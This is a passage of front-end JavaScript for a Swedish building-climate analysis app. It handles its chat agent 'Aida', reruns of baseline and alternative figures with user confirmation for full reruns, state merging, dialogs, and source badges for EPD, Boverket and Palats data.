    alternatives: state.alternatives || null,
    selections: (state.selections && Object.keys(state.selections).length) ? state.selections : null,
    attachments: attachmentRefs(),
    // Only from Chatt. Without it the server offers no block tools, so a question
    // asked in Stegvis is answered in the chat as before.
    sheet: isDoc() ? (state.sheet || emptySheet()) : null,
    pending_questions: pendingQuestions(),
  };
  const r = await authFetch('/api/route', {method:'POST', headers:{'Content-Type':'application/json'},
    body: JSON.stringify(body)});
  const d = await r.json();
  if (d.error) throw new Error(d.error);
  return d;
}

// === Conversational chat (agent with tool-use) ===
async function runChat(text, userEntry) {
  setLoading(true);
  // Tag before building the body, so the current message rides in `history` the
  // way it always has. run_chat_agent drops that trailing user turn before it
  // appends `message`, so the model still sees it once.
  // Every caller displays the message first and hands us its entry. Warn rather
  // than push a second one: a duplicate would render twice after a reload.
  if (userEntry) userEntry.role = 'user';
  else console.warn('runChat utan conversation-entry: turen sparas inte i modellens kontext');
  const epoch = analysisEpoch;
  const idsBefore = new Set(((state.project && state.project.components) || []).map(c => c.id));
  try {
    const body = {
      message: text,
      history: llmHistory().slice(-10),
      project: state.project || null,
      baseline: state.baseline || null,
      alternatives: state.alternatives || null,
      selections: (state.selections && Object.keys(state.selections).length) ? state.selections : null,
      // So Aida talks about the figures the user is looking at, and so a
      // material change made in the chat drops a stale manual figure exactly
      // as the same change made in a cell does.
      overrides: state.overrides,
      attachments: attachmentRefs(),
      sheet: isDoc() ? (state.sheet || emptySheet()) : null,
      mode: state.mode || 'stepwise',
    };
    const r = await authFetch('/api/chat', {method:'POST', headers:{'Content-Type':'application/json'},
      body: JSON.stringify(body)});
    const d = await r.json();
    if (lateReply(epoch)) return;
    if (d.error) { addMsg('Fel: ' + d.error, 'system'); setLoading(false); return; }

    applyAgentStateUpdates(d.state_updates);

    addReply(d.reply);
    // Taken when Aida answered, and also when she acted without a word: sent
    // again, "lägg till golvlist" would add a second one.
    // The server sends only the keys a tool touched.
    const su = d.state_updates || {};
    const acted = Object.keys(su).length > 0;
    if (acted || String(d.reply == null ? '' : d.reply).trim()) messageTaken();

    // Chat agent may have requested baseline/alternatives reruns. Execute them
    // sequentially so each action sees state from the previous one's merge.
    // Keep loading true throughout so the user cannot send a second message
    // mid-rerun and race the state.baseline / state.alternatives merge.
    const pendingActions = withRunsForAdded(d.state_updates && d.state_updates.pending_actions, idsBefore, state);
    if (pendingActions.length > 0) {
      await processPendingActions(pendingActions);
    }
    if (epoch === analysisEpoch) setLoading(false);
  } catch(e) {
    if (lateReply(epoch)) return;
    addMsg('Fel: ' + e.message, 'system'); setLoading(false);
  }
}

// A component the chat added after the baseline has no baseline and no
// alternatives until they are run for it. The chat agent is told to ask for
// both in the same turn; this makes sure of it, so the component never sits in
// the project without figures (testgruppen 2026-10-12). Scoped to the new ids,
// so every other choice stays. Before the baseline step there is nothing to
// run: the new component is simply part of the project.
function withRunsForAdded(actions, idsBefore, st) {
  const list = Array.isArray(actions) ? actions.slice() : [];
  if (!st.baseline) return list;
  const added = ((st.project && st.project.components) || []).map(c => c.id).filter(id => !idsBefore.has(id));
  if (!added.length) return list;
  const covered = (type, id) => list.some(a => a.type === type && Array.isArray(a.component_ids)
    && (a.component_ids.length === 0 || a.component_ids.indexOf(id) >= 0));
  const baseline = added.filter(id => !covered('rerun_baseline', id));
  if (baseline.length) list.push({type: 'rerun_baseline', component_ids: baseline, reason: 'ny komponent'});
  if (st.alternatives) {
    const alts = added.filter(id => !covered('rerun_alternatives', id));
    if (alts.length) list.push({type: 'rerun_alternatives', component_ids: alts, reason: 'ny komponent'});
  }
  return list;
}

// Execute reruns requested by the chat agent. Full reruns (empty component_ids)
// require an extra click; partial reruns run immediately since the user already
// initiated them via the chat correction. We pass orchestrated=true so the
// inner rerun functions do not toggle setLoading per action — runChat already
// holds setLoading(true) for the whole sequence to prevent the user from
// sending a second chat message that would race the state merges.
//
// Defense in depth against the prompt-only confirmation gate: if the agent
// emits explicit component_ids that cover every component in the project, we
// re-classify the action as full and route it to the confirmation button. The
// LLM cannot bypass the confirm gate by spelling out every id.
async function processPendingActions(actions) {
  const totalComponents = (state.project && Array.isArray(state.project.components))
    ? state.project.components.length : 0;
  const knownIds = new Set(
    (state.project && Array.isArray(state.project.components))
      ? state.project.components.map(c => c.id) : []
  );

  // Sort: rerun_baseline before rerun_alternatives for the same scope, so the
  // alternatives call sees the freshly recomputed baseline. The LLM can emit
  // them in any order and nothing in the schema enforces it.
  const ordered = [...actions].sort((a, b) => {
    if (a.type === b.type) return 0;
    if (a.type === 'rerun_baseline') return -1;
    if (b.type === 'rerun_baseline') return 1;
    return 0;
  });

  // The actions were asked for on this analysis. After a switch, state.project
  // is another one whose component ids may well repeat ("c1"), so the rest of
  // the list must not run against it.
  const epoch = analysisEpoch;
  for (const action of ordered) {
    if (epoch !== analysisEpoch) return;
    try {
      let cids = Array.isArray(action.component_ids) ? action.component_ids.filter(c => knownIds.has(c)) : [];
      // Empty after filter (unknown ids) and not originally full means we have
      // nothing actionable. Skip rather than treat as "all".
      const originallyEmpty = !Array.isArray(action.component_ids) || action.component_ids.length === 0;
      if (!originallyEmpty && cids.length === 0) {
        addMsg('Hoppar över ' + action.type + ': inga giltiga komponent-id.', 'system');
        continue;
      }
      // Re-classify as full when explicit list covers every component. Not the
      // rerun an answer set off (answer_question, which the server marks): it
      // is one component by construction, and in a project with one component
      // the user would answer and then be asked to confirm "kör om alla".
      const coversAll = !action.answers && totalComponents > 0 && cids.length === totalComponents;
      const isFull = originallyEmpty || coversAll;

      if (action.type === 'rerun_baseline') {
        if (isFull) {
          renderActionRow(
            'Bekräfta: räkna om hela baslinjen' + (action.reason ? ' (' + action.reason + ')' : ''),
            async () => { await runBaselineForComponents([], action.reason, false); },
          );
        } else {
          await runBaselineForComponents(cids, action.reason, true);
        }
      } else if (action.type === 'rerun_alternatives') {
        if (isFull) {
          renderActionRow(
            'Bekräfta: kör om alla alternativ' + (action.reason ? ' (' + action.reason + ')' : ''),
            async () => { await runAlternativesForComponents([], action.user_feedback, action.reason, false); },
          );
        } else {
          await runAlternativesForComponents(cids, action.user_feedback, action.reason, true);
        }
      } else {
        addMsg('Okänd åtgärd från chatten: ' + action.type, 'system');
      }
    } catch (e) {
      addMsg('Fel vid ' + action.type + ': ' + e.message, 'system');
    }
  }
}

// Partial baseline rerun. `componentIds` empty = full rerun (same outcome as
// runBaseline but without the pipeline side effects like tab switching).
// `orchestrated=true` means runChat already holds setLoading(true) for the
// whole pending_actions sequence — do not toggle it per call, otherwise the
// user can fire a second chat message in the gap between two reruns.
async function runBaselineForComponents(componentIds, reason, orchestrated) {
  if (!state.project) {
    addMsg('Inget projekt att räkna baslinje på.', 'system');
    return;
  }
  const isFull = !componentIds || componentIds.length === 0;
  const scope = isFull
    ? 'hela baslinjen'
    : 'komponent(er) ' + componentIds.join(', ');
  const reasonNote = reason ? ' (' + reason + ')' : '';
  addMsg('Aida räknar om ' + scope + reasonNote + '...', 'system');
  if (!orchestrated) setLoading(true);
  const epoch = analysisEpoch;
  try {
    const body = {project: state.project};
    if (!isFull) body.component_ids = componentIds;
    const r = await authFetch('/api/baseline', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify(body),
    });
    const d = await r.json();
    if (lateReply(epoch)) return;
    if (d.error) {
      addMsg('Fel vid baslinjebberäkning: ' + d.error, 'system');
      notifyStepDone('baseline_rerun', false);
      // Respect orchestration: runChat holds the lock for the whole pending
      // sequence. Unlocking here would let a user message race the merges.
      if (!orchestrated) setLoading(false);
      return;
    }
    backfillIntent();
    if (isFull) {
      state.baseline = d;
      state.alternatives = null;
      // Bindings cannot survive an emptied alternatives bag, but the intent
      // does: the alternatives rerun that follows rebinds whatever is still
      // on offer (increment 3).
      state.selections = {};
      state.reportMarkdown = null;
    } else {
      mergeBaselineDelta(d, new Set(componentIds));
      invalidateDownstreamFor(new Set(componentIds));
    }
    scheduleAutoSave();
    refreshResults();
    addMsg('Baslinje uppdaterad' + (isFull ? '' : ' för ' + componentIds.join(', ')) + '.', 'system');
    notifyStepDone('baseline_rerun', true, isFull ? null : componentIds.join(', '));
  } catch (e) {
    if (lateReply(epoch)) return;
    addMsg('Fel vid baslinjebberäkning: ' + e.message, 'system');
    notifyStepDone('baseline_rerun', false);
  } finally {
    if (!orchestrated && epoch === analysisEpoch) setLoading(false);
  }
}

async function runAlternativesForComponents(componentIds, userFeedback, reason, orchestrated) {
  if (!state.project || !state.baseline) {
    addMsg('Saknar projekt eller baslinje för alternativ.', 'system');
    return;
  }
  const isFull = !componentIds || componentIds.length === 0;
  const scope = isFull
    ? 'alla alternativ'
    : 'alternativ för komponent(er) ' + componentIds.join(', ');
  const reasonNote = reason ? ' (' + reason + ')' : '';
  const feedbackNote = userFeedback ? ' Önskemål (sparas som stående): ' + userFeedback + '.' : '';
  addMsg('Aida kör om ' + scope + reasonNote + feedbackNote + '...', 'system');
  if (!orchestrated) setLoading(true);
  const epoch = analysisEpoch;
  try {
    const body = {project: state.project, baseline: state.baseline};
    if (!isFull) body.component_ids = componentIds;
    // Replay standing directives for this scope (and persist any new feedback as
    // one). So a rerun triggered by anything — even a material change with no new
    // feedback — still carries "tänk bredare", "bara svenska" etc.
    const fb = effectiveFeedback(isFull ? [] : componentIds, userFeedback);
    if (fb) body.user_feedback = fb;
    body.no_question_ids = settledComponentIds();
    const r = await authFetch('/api/alternatives', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify(body),
    });
    const d = await r.json();
    if (lateReply(epoch)) return;
    if (d.error) {
      addMsg('Fel vid alternativsökning: ' + d.error, 'system');
      notifyStepDone('alternatives_rerun', false);
      // Respect orchestration (see runBaselineForComponents).
      if (!orchestrated) setLoading(false);
      return;
    }
    backfillIntent();
    if (isFull) {
      state.alternatives = d;
    } else {
      mergeAlternativesDelta(d, new Set(componentIds));
    }
    // Rebind rather than invalidate (increment 3). A "tänk bredare"-rerun is a
    // superset, so the choice is usually still right there; dropping it blindly
    // is Johanna's punkt 5. Runs after the merge so it sees the final bag.
    reportReconcile(reconcileSelections(isFull ? null : componentIds));
    state.reportMarkdown = null;
    scheduleAutoSave();
    refreshResults();
    addMsg('Alternativ uppdaterade' + (isFull ? '' : ' för ' + componentIds.join(', ')) + '.', 'system');
    // A rerun can ask too: a new component, or an answer that opened another
    // question. Only what this rerun covered, so a question already in the
    // chat for another component is not repeated.
    const rerunAsks = alternativeQuestionsMsg(alternativeQuestions(d)
      .filter(q => isFull || componentIds.indexOf(q.cid) !== -1));
    if (rerunAsks) addMsg(rerunAsks, 'bot');
    notifyStepDone('alternatives_rerun', true, isFull ? null : componentIds.join(', '));
  } catch (e) {
    if (lateReply(epoch)) return;
    addMsg('Fel vid alternativsökning: ' + e.message, 'system');
    notifyStepDone('alternatives_rerun', false);
  } finally {
    if (!orchestrated && epoch === analysisEpoch) setLoading(false);
  }
}

// Replace baseline entries in place, filtered to the components actually
// requested. cidSet acts as a defensive whitelist: a server returning more
// components than requested (regression or future code path) cannot silently
// overwrite unrelated state.
function mergeBaselineDelta(delta, cidSet) {
  if (!delta || !Array.isArray(delta.components)) return;
  const allowed = (delta.components || []).filter(c => cidSet.has(c.component_id));
  if (!state.baseline || !Array.isArray(state.baseline.components)) {
    state.baseline = {components: allowed};
    return;
  }
  const newById = new Map(allowed.map(c => [c.component_id, c]));
  state.baseline.components = state.baseline.components.map(c => newById.get(c.component_id) || c);
  for (const c of allowed) {
    if (!state.baseline.components.find(x => x.component_id === c.component_id)) {
      state.baseline.components.push(c);
    }
  }
}

function mergeAlternativesDelta(delta, cidSet) {
  if (!delta || !Array.isArray(delta.components)) return;
  const allowed = (delta.components || []).filter(c => cidSet.has(c.component_id));
  if (!state.alternatives || !Array.isArray(state.alternatives.components)) {
    state.alternatives = {components: allowed, commentary: delta.commentary || ''};
    return;
  }
  const newById = new Map(allowed.map(c => [c.component_id, c]));
  state.alternatives.components = state.alternatives.components.map(c => newById.get(c.component_id) || c);
  for (const c of allowed) {
    if (!state.alternatives.components.find(x => x.component_id === c.component_id)) {
      state.alternatives.components.push(c);
    }
  }
  if (delta.commentary) state.alternatives.commentary = delta.commentary;
}

// When baseline is rerun for a subset of components, downstream (alternatives,
// selections, report) for those same components is stale by definition.
function invalidateDownstreamFor(cidSet) {
  // Binding goes, intent stays (increment 3). The chat agent emits
  // rerun_baseline before rerun_alternatives for the same scope, and this is
  // the step that used to destroy the choice the next step could have restored.
  backfillIntent();
  if (state.alternatives && Array.isArray(state.alternatives.components)) {
    state.alternatives.components = state.alternatives.components.filter(c => !cidSet.has(c.component_id));
    if (state.alternatives.components.length === 0) state.alternatives = null;
  }
  if (state.selections) {
    Object.keys(state.selections).forEach(cid => { if (cidSet.has(cid)) delete state.selections[cid]; });
  }
  state.reportMarkdown = null;
}

// Apply state deltas returned by the chat agent.
function applyAgentStateUpdates(updates) {
  if (!updates || typeof updates !== 'object') return;
  let touched = false;
  // If the agent returns a fresh baseline/alternatives bag, skaling was applied
  // and no stale warning is needed. Otherwise we flag stale on project mutation.
  let baselineStale = false;
  let altsStale = false;
  let materialChanged = false;

  if (updates.project) {
    const prevIds = new Set((state.project?.components || []).map(c => c.id));
    const newIds = new Set((updates.project.components || []).map(c => c.id));
    const sameIds = prevIds.size === newIds.size && [...prevIds].every(id => newIds.has(id));
    // Detect material/category change vs pure quantity change. If category or
    // name changed on any matching component, the baseline value for it is
    // stale and only a recompute restores correctness.
    if (state.project && sameIds) {
      const prevById = new Map(state.project.components.map(c => [c.id, c]));
      for (const c of updates.project.components) {
        const p = prevById.get(c.id);
        if (p && (p.category !== c.category || p.name !== c.name)) {
          materialChanged = true;
          break;
        }
      }
    } else if (state.project && !sameIds) {
      // Added or removed component => baseline coverage changed.
      materialChanged = true;
    }
    state.project = updates.project;
    touched = true;
    if (!('baseline' in updates)) baselineStale = true;
    if (!('alternatives' in updates)) altsStale = true;
    // If components were removed, mirror in baseline/alternatives/selections.
    if (!sameIds) {
      if (state.baseline && state.baseline.components) {
        state.baseline.components = state.baseline.components.filter(c => newIds.has(c.component_id));
      }
      if (state.alternatives && state.alternatives.components) {
        state.alternatives.components = state.alternatives.components.filter(c => newIds.has(c.component_id));
      }
      if (state.selections) {
        Object.keys(state.selections).forEach(cid => { if (!newIds.has(cid)) delete state.selections[cid]; });
      }
      // Drop directives and selection intent belonging to removed components.
      // Removal is the only thing that ends intent (increment 3).
      pruneDirectives([...prevIds].filter(id => !newIds.has(id)));
      dropIntent([...prevIds].filter(id => !newIds.has(id)));
    }
  }

  if (updates.baseline) {
    state.baseline = updates.baseline;
    touched = true;
  }
  if (updates.alternatives) {
    state.alternatives = updates.alternatives;
    touched = true;
  }
  if (updates.selections) {
    state.selections = updates.selections;
    // The agent writes the bag wholesale; adopt it as intent so a later rerun
    // carries the agent's choice, not an older one (increment 3).
    adoptAgentSelections();
    touched = true;
  }
  // Presence, not truthiness. The guard that actually carries the emptiness sits
  // on the server, in build_state_updates: an empty dict is falsy in PYTHON, so
  // `if overrides:` there would drop the key and never tell the client that the
  // last override went. Here the same shape is defence in depth rather than the
  // fix, because {} is truthy in JS. It earns its place on one input: an explicit
  // null, which `if (updates.overrides)` would skip while leaving the stale bag
  // on screen. The four bags above are never legitimately empty, so the trap is
  // not there.
  if (Object.prototype.hasOwnProperty.call(updates, 'overrides')) {
    state.overrides = updates.overrides || {};
    touched = true;
  }
  // Same test, same reasoning: unbinding the last EPD or clearing the last
  // installed row leaves the bag empty, and that emptiness is the edit.
  if (Object.prototype.hasOwnProperty.call(updates, 'as_built')) {
    state.as_built = updates.as_built || {};
    touched = true;
    // The outcome table is derived server-side, so it does not follow from the
    // new bag by itself. Without this the numbers on screen belong to the
    // previous edit.
    if (isFollowup()) refreshFollowup();
  }
  // The sheet by the same test: Aida removing her last block leaves it empty, and
  // the empty sheet is what has to be drawn. Merged rather than replaced, so a
  // note written while she was answering survives her answer.
  if (Object.prototype.hasOwnProperty.call(updates, 'sheet')) {
    const incoming = (updates.sheet && Array.isArray(updates.sheet.blocks)) ? updates.sheet : emptySheet();
    state.sheet = mergeSheet(incoming, state.sheet);
    touched = true;
  }

  if (touched) {
    refreshResults();
    scheduleAutoSave();
  }

  // Surface staleness only when the agent couldn't scale — i.e. project changed but baseline/alternatives didn't come back.
  // For material/category changes we surface a concrete action button so the user does not have to guess
  // (chat agent's prompt promises a "Räkna om baslinjen"-button after such changes).
  if (baselineStale && state.baseline) {
    if (materialChanged) {
      renderRecomputeBaselineAction();
    } else {
      addMsg('⚠️ Baslinjen är nu inaktuell efter ändringen. Kör om den för att få nya värden.', 'system');
    }
  }
  if (altsStale && state.alternatives) {
    if (materialChanged) {
      renderRecomputeAlternativesAction();
    } else {
      addMsg('⚠️ Alternativen är nu inaktuella efter ändringen. Kör om dem för aktuella förslag.', 'system');
    }
  }
}

// Action-button row inside the chat. Used after material/category change so the user can recompute
// without typing or hunting for a hidden control.
function renderActionRow(label, handler) {
  document.querySelectorAll('.msg.action-row[data-label="' + label + '"]').forEach(el => el.remove());
  const el = document.createElement('div');
  el.className = 'msg bot action-row';
  el.dataset.label = label;
  const btn = document.createElement('button');
  btn.type = 'button';
  btn.className = 'action-btn';
  btn.textContent = label;
  btn.onclick = async () => {
    btn.disabled = true;
    try { await handler(); } finally { el.remove(); }
  };
  el.appendChild(btn);
  document.getElementById('messages').appendChild(el);
  el.scrollIntoView({behavior:'smooth'});
}

function renderRecomputeBaselineAction() {
  renderActionRow('Räkna om baslinjen', async () => { await runBaseline(); });
}

function renderRecomputeAlternativesAction() {
  renderActionRow('Sök nya alternativ', async () => { await runAlternatives(); });
}

// === Helpers ===
// About modal (Feature 5)
function openAbout() {
  const box = document.getElementById('aboutMethod');
  if (box && !box.dataset.rendered) {
    const source = document.getElementById('aboutMethodSource');
    const md = source ? JSON.parse(source.textContent || '""') : '';
    // The file's own title would repeat the dialog's heading.
    box.innerHTML = renderMd(md.replace(/^# .*\n+/, ''));
    box.dataset.rendered = '1';
  }
  document.getElementById('aboutModal').style.display = 'flex';
}
function closeAbout() { document.getElementById('aboutModal').style.display = 'none'; }
document.addEventListener('keydown', e => { if (e.key === 'Escape') { closeAbout(); closeWelcome(); closeProjectMeta(); } });

// === Fastighet och tidpunkt ===
// Vilken byggnad analysen gäller och ungefär när arbetet ska ske. Båda frivilliga,
// och medvetet utanför analysflödet: inget steg läser dem idag. De finns för att en
// samling analyser ska gå att läsa som ett bestånd över tid i stället för som lösa
// rapporter. Efterfrågat av Anna Florqvist 2026-09-07.
let _projectMetaReturnFocus = null;

function openProjectMeta() {
  document.getElementById('projectMenu').style.display = 'none';
  _projectMetaReturnFocus = document.activeElement;
  document.getElementById('metaPropertyRef').value = state.propertyRef || '';
  document.getElementById('metaPlannedStart').value = state.plannedStart || '';
  document.getElementById('projectMetaModal').style.display = 'flex';
  document.getElementById('metaPropertyRef').focus();
}

function closeProjectMeta() {
  const m = document.getElementById('projectMetaModal');
  // Guarded because Escape fires this for every dialog. Without the check, a
  // closed dialog would still yank focus back on every Escape press.
  if (!m || m.style.display === 'none') return;
  m.style.display = 'none';
  if (_projectMetaReturnFocus && _projectMetaReturnFocus.focus) _projectMetaReturnFocus.focus();
  _projectMetaReturnFocus = null;
}

function saveProjectMeta() {
  state.propertyRef = document.getElementById('metaPropertyRef').value.trim();
  // A browser without <input type="month"> renders a plain text box, so the value
  // can be anything. Only a well-formed month is kept; the column is a DATE and a
  // bad string would fail the save rather than this one field.
  const month = document.getElementById('metaPlannedStart').value.trim();
  state.plannedStart = /^\d{4}-(0[1-9]|1[0-2])$/.test(month) ? month : '';
  closeProjectMeta();
  if (HAS_SUPABASE && currentUser) scheduleAutoSave();
}

// === Välkomstdialog ===
// Kryssrutan är en preferens, inte en engångshandling: den speglar sparat läge
// när dialogen öppnas och skrivs när den stängs, oavsett hur den stängs.
const WELCOME_KEY = 'aida_welcome_seen';
let _welcomeReturnFocus = null;

function welcomeSuppressed() {
  try { return localStorage.getItem(WELCOME_KEY) === '1'; } catch (e) { return false; }
}

function openWelcome(force) {
  const m = document.getElementById('welcomeModal');
  if (!m || m.style.display === 'flex') return;
  if (!force && welcomeSuppressed()) return;
  const chk = document.getElementById('welcomeDontShow');
  if (chk) chk.checked = welcomeSuppressed();
  _welcomeReturnFocus = document.activeElement;
  m.style.display = 'flex';
  // preventScroll: annars rullar fokuseringen rutan förbi sin egen rubrik när
  // innehållet är högre än fönstret.
  const btn = document.getElementById('welcomeStartBtn');
  if (btn) btn.focus({preventScroll: true});
}

function closeWelcome() {
  const m = document.getElementById('welcomeModal');
  if (!m || m.style.display !== 'flex') return;
  const chk = document.getElementById('welcomeDontShow');
  try {
    if (chk && chk.checked) localStorage.setItem(WELCOME_KEY, '1');
    else localStorage.removeItem(WELCOME_KEY);
  } catch (e) {}
  m.style.display = 'none';
  if (_welcomeReturnFocus && _welcomeReturnFocus.focus) _welcomeReturnFocus.focus();
  _welcomeReturnFocus = null;
}

// Håll tabbningen inne i dialogen så länge den är öppen.
document.addEventListener('keydown', e => {
  if (e.key !== 'Tab') return;
  const m = document.getElementById('welcomeModal');
  if (!m || m.style.display !== 'flex') return;
  const focusable = m.querySelectorAll('button, input, a[href]');
  if (!focusable.length) return;
  const first = focusable[0], last = focusable[focusable.length - 1];
  if (e.shiftKey && document.activeElement === first) { e.preventDefault(); last.focus(); }
  else if (!e.shiftKey && document.activeElement === last) { e.preventDefault(); first.focus(); }
});

// Reasoning toggle (Feature 2)
function toggleReasoning(id, e) {
  e.stopPropagation();
  const row = document.getElementById('reasoning-' + id);
  if (!row) return;
  const isHidden = row.style.display === 'none';
  row.style.display = isHidden ? '' : 'none';
  e.target.textContent = isHidden ? 'D\u00f6lj' : 'Visa mer';
}

// Since 2026-12-01 every figure is GWP-GHG, the baseline's indicator, where the
// declaration gives it (Henric: alternatives from their own EPDs, on comparable
// figures; DECISIONS.md 3). A declaration that gives none keeps GWP-fossil, a
// different basis than the rest of the table, and the badge says so beside the
// source rather than in a tooltip nobody opens. Until then it was the other way
// round: the badge marked the few GWP-GHG figures (#550). An EPD row saved before
// the switch carries no basis and is GWP-fossil, so it is marked too.
function gwpBasisBadge(alt) {
  if (!alt) return '';
  const fossil = alt.gwp_basis === 'fossil'
    || (!alt.gwp_basis && /^\[EPD\]/.test(alt.source || ''));
  if (!fossil) return '';
  return '<span class="source-badge source-aggregate" title="Bygger på GWP-fossil, '
    + 'inte GWP-GHG som baslinjen och resten av tabellen: produktens deklaration '
    + 'anger inte GWP-GHG. Skillnaden är oftast liten men inte samma mått.">'
    + 'GWP-fossil</span> ';
}

// On the search hit, not on the row after binding. The choice between two
// declarations is made here, and a marking that only appears once the row is
// bound arrives after the decision it was meant to inform.
function estimatedBadge(c) {
  if (!c || c.gwp_source !== 'estimated') return '';
  return '<span class="source-badge source-aggregate" title="Deklarationen är '
    + 'riktig och går att slå upp, men siffran är uppskattad ur den i stället '
    + 'för avläst ur den. Det står också i klimatredovisningen.">Uppskattad</span>';
}

// The Palats source string is an identifier ("palats.app/listing/39999"), and
// until 2026-09-14 it was shown as if it were an address. Typed into a browser
// it redirects to palats.io and 404s; the link in "Visa mer" went to a login
// page. Show the listing number, and link it when the row carries a real URL.
// Only palats.app links are rendered: analyses round-trip through user-editable
// rows, and an href is the one place an injected value would do more than
// display wrongly.
// Only /shop/<slug>/listing/<id> opens without an account. A seller with no
// public shop (Sola's furniture, HENRIC-3365) is linked to /web/listing/<id>,
// which shows a login form, and the row says so next to the link. Read from
// the URL, as palats_client.listing_requires_login does, so rows saved before
// the note existed get it too.
function palatsSourceLabel(source, url) {
  const m = /listing\/([A-Za-z0-9_-]+)/.exec(source || '');
  const label = m ? 'annons #' + m[1] : String(source || '').replace('[Palats] ', '');
  if (typeof url === 'string' && /^https:\/\/palats\.app\//.test(url)) {
    const link = '<a class="palats-link" href="' + esc(url) + '" target="_blank" rel="noopener">' + esc(label) + ' ↗</a>';
    if (/^https:\/\/palats\.app\/shop\//.test(url)) return link;
    return link + ' <span class="palats-login-note">(kräver inloggning på Palats)</span>';
  }
  return esc(label);
}

// The Källa cell of the baseline row in the alternatives table. The row's own
// source (Boverkets klimatdatabas, Environdec EPD-typvärde, Uppskattning),
// rendered like every other source, never the method's name: until 2026-12-01
// the cell said "NollCO2" after the badge, after the report had stopped saying
// it. Same rule as aggregate.baseline_source: a manual figure is nobody's
// database value, and a placeholder says the source was not kept.
function baselineSourceCell(row, overridden) {
  if (overridden) return esc('Manuellt angivet värde');
  const own = (row && typeof row.source === 'string') ? row.source.trim() : '';
  if (!own || own === 'NollCO2' || own === 'N/A') {
    return esc('Baslinjens referensvärde (källan sparades inte med analysen)');
  }
  return formatSource(own);
}

function formatSource(source, url) {
  if (!source) return '';
  if (source.startsWith('[EPD]')) return '<span class="source-badge source-verified">EPD</span>' + esc(source.replace('[EPD] ', ''));
  if (source.startsWith('[Palats]')) return '<span class="source-badge source-verified">Palats</span>' + palatsSourceLabel(source, url);
  if (source === '[Bevara] lager') return 'Inget tillförs';
  if (source.startsWith('[Bevara]')) return '<span class="source-badge source-verified">BVK</span>Boverket, åtgång uppskattad';
  if (source.includes('Boverket')) return '<span class="source-badge source-verified">BVK</span>' + esc(source);
  // EPD-typvärde: the category's EPDs averaged the way Boverket's typical
  // values are (DECISIONS.md 26) — better than Uppskattning, less precise than
  // a single verified EPD. Stands in for Boverket where Boverket lacks the product.
  if (source.includes('EPD-typvärde') || source.includes('EPD-medel') || source.includes('EPD-median')) return '<span class="source-badge source-aggregate">EPD-typvärde</span>' + esc(source);
  if (source.includes('EPD') || source.includes('Environdec')) return '<span class="source-badge source-verified">EPD</span>' + esc(source);
  if (source.startsWith('[Uppskattning]')) return '<span class="source-badge source-estimate">Est.</span>' + esc(source.replace('[Uppskattning] ', ''));
  if (source.includes('Uppskattning')) return '<span class="source-badge source-estimate">Est.</span>' + esc(source);
  return esc(source);
}

function getTypeBadge(alt) {
  if (alt.alternative_type === 'info') return '<span class="type-badge" style="background:var(--kk-gray-100);color:var(--kk-gray-500)">Info</span>';
  if (alt.alternative_type === 'preserve') return '<span class="type-badge type-preserve">Bevara</span>';
  if (alt.alternative_type === 'reuse') return '<span class="type-badge type-reuse">\u00c5terbruk</span>';
  if (alt.alternative_type === 'climate_optimized') return '<span class="type-badge type-optimized">Klimatopt.</span>';
  return '<span class="type-badge type-baseline">Baslinje</span>';
}

// === Tab renderers ===
function quantitySourceBadge(src) {
  if (src === 'user_specified') return '<span class="source-badge source-verified" title="Antalet kommer fr\u00e5n din projektbeskrivning">Du angav</span>';
  return '<span class="source-badge source-estimate" title="Aida uppskattade antalet utifr\u00e5n area och byggnadstyp \u2014 granska om n\u00e5got verkar fel">Aida uppskattat</span>';
}

// Snapshot of the inferred text at the moment edit was opened. Restores
// on Cancel even if state.project was swapped by a concurrent chat-agent
// update mid-edit.
let _naEditSnapshot = null;

function renderNeedsAnalysis(na) {
  // Editorial pairing: user voice (gray) \u2194 Aida voice (red), with vertical
  // accent stripes and a clear visual transition between them.
  const hasAny = na && (
    (na.from_user || '').trim() ||
    (na.inferred || '').trim() ||
    (Array.isArray(na.assumptions) && na.assumptions.length) ||
    (Array.isArray(na.would_clarify) && na.would_clarify.length)
  );
  if (!hasAny) {
    return '<div class="needs-card">' +
      '<div class="needs-card-head"><div class="needs-card-title">Aidas behovsanalys</div></div>' +
      '<div class="needs-empty">Ingen behovsanalys finns f\u00f6r det h\u00e4r projektet \u2014 analysen tillkom efter att projektet skapades. K\u00f6ra om intake i chatten ger en analys som styr alternativvalet.</div></div>';
  }
  const fromUser = na.from_user || '';
  const inferred = na.inferred || '';
  const assumptions = Array.isArray(na.assumptions) ? na.assumptions : [];
  const clarify = Array.isArray(na.would_clarify) ? na.would_clarify : [];

  let html = '<div class="needs-card">';
  html += '<div class="needs-card-head">';
  html += '<div class="needs-card-title">Aidas behovsanalys</div>';
  html += '<div class="needs-card-sub">Granska f\u00f6re baslinje \u00b7 korrigera om Aidas l\u00e4sning \u00e4r fel</div>';
  html += '</div>';
  html += '<div class="needs-body">';

  // User voice block
  html += '<div class="voice-block voice-user">';
  html += '<div class="voice-label"><span class="dot"></span>Du sa</div>';
  html += '<div class="voice-text">' + (fromUser ? esc(fromUser) : '<em class="empty">(inget direkt fr\u00e5n din beskrivning)</em>') + '</div>';
  html += '</div>';

  // Transition
  html += '<div class="voice-transition">\u2193 Aidas l\u00e4sning av detta</div>';

  // Aida voice block with edit affordance
  html += '<div class="voice-block voice-aida" id="aidaVoiceBlock">';
  html += '<div class="voice-aida-actions">';
  html += '<button type="button" class="voice-aida-edit" id="naEditBtn" onclick="toggleNeedsEdit()">';
  html += '<svg viewBox="0 0 16 16" fill="none" stroke="currentColor" stroke-width="1.8"><path d="M11 2l3 3-9 9H2v-3l9-9z"/></svg>';
  html += 'Justera Aidas l\u00e4sning</button>';
  html += '</div>';
  html += '<div class="voice-label"><span class="dot"></span>Aida tolkar</div>';
  html += '<div class="voice-text" id="naInferredView">' + (inferred ? esc(inferred) : '<em class="empty">(ingen inferens)</em>') + '</div>';
  // Empty textarea \u2014 value populated via .value to preserve quotes/ampersands
  html += '<textarea class="voice-aida-textarea" id="naInferredEdit"></textarea>';
  html += '<div class="voice-aida-edit-actions" id="naEditActions">';
  html += '<button type="button" class="btn-na-cancel" onclick="cancelNeedsEdit()">Avbryt</button>';
  html += '<button type="button" class="btn-na-save" onclick="saveNeedsEdit()">Spara</button>';
  html += '</div>';
  html += '</div>';

  // Meta row \u2014 assumptions + would_clarify
  if (assumptions.length || clarify.length) {
    html += '<div class="needs-meta-row">';
    html += '<div>';
    if (assumptions.length) {
